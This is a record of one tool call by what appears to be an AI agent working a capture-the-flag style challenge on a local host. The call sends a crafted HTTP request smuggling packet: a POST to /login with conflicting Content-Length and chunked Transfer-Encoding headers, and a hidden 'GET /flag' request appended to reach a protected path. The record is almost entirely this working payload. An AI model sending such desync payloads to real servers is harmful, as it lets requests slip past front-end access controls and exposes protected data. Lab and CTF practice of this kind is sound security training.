# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"CL:6 精确覆盖\\\"0\\\\r\\\\n\\\\r\\\\n\\\"之前的位置: 后端按 TE 会读 0 结束块后把尾部 GET /flag 当第二请求; 观测响应","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":2048,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /flag HTTP/1.1\r\nHost: 127.0.0.1:33068\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":8},"identifier":"clte_flag_tail"}
```

